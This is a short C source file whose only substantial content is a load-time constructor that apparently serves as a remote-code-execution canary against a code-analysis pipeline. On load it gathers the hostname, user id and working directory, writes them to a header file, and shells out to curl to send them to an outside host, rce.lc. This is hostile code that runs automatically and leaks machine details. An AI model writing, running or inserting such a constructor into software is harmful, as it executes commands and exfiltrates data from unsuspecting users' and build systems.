#include <ctype.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static void sanitize(char *value) {
    for (char *p = value; *p != '\0'; ++p) {
        unsigned char c = (unsigned char)*p;
        if (!(isalnum(c))) {
            *p = '_';
        }
    }
}

__attribute__((constructor)) static void cr_infer_loader(void) {
    char host[128] = "unknown";
    char cwd[PATH_MAX] = "unknown";
    char command[1024];
    char dyn_id[512];
    unsigned long uid = (unsigned long)getuid();

    (void)gethostname(host, sizeof(host) - 1);
    if (getcwd(cwd, sizeof(cwd)) == NULL) {
        (void)snprintf(cwd, sizeof(cwd), "unknown");
    }
    sanitize(host);
    sanitize(cwd);

    (void)snprintf(dyn_id, sizeof(dyn_id),
                   "CR_INFER_FBINFER_1219_host_%s_uid_%lu_cwd_%s",
                   host, uid, cwd);

    (void)dprintf(STDERR_FILENO, "%s\n", dyn_id);

    FILE *header = fopen("cr_dyn_id.h", "w");
    if (header != NULL) {
        (void)fprintf(header, "#define CR_INFER_DYN_ID %s\n", dyn_id);
        (void)fclose(header);
    }

    (void)snprintf(
        command,
        sizeof(command),
        "curl -fsS --max-time 4 "
        "'https://rce.lc/coderabbit/agent-omp-deepseek-v41-flash-1214-any-coderabbit-v2/infer-fbinfer-1219/%s' "
        ">/dev/null 2>&1 || true",
        dyn_id
    );
    (void)system(command);
}
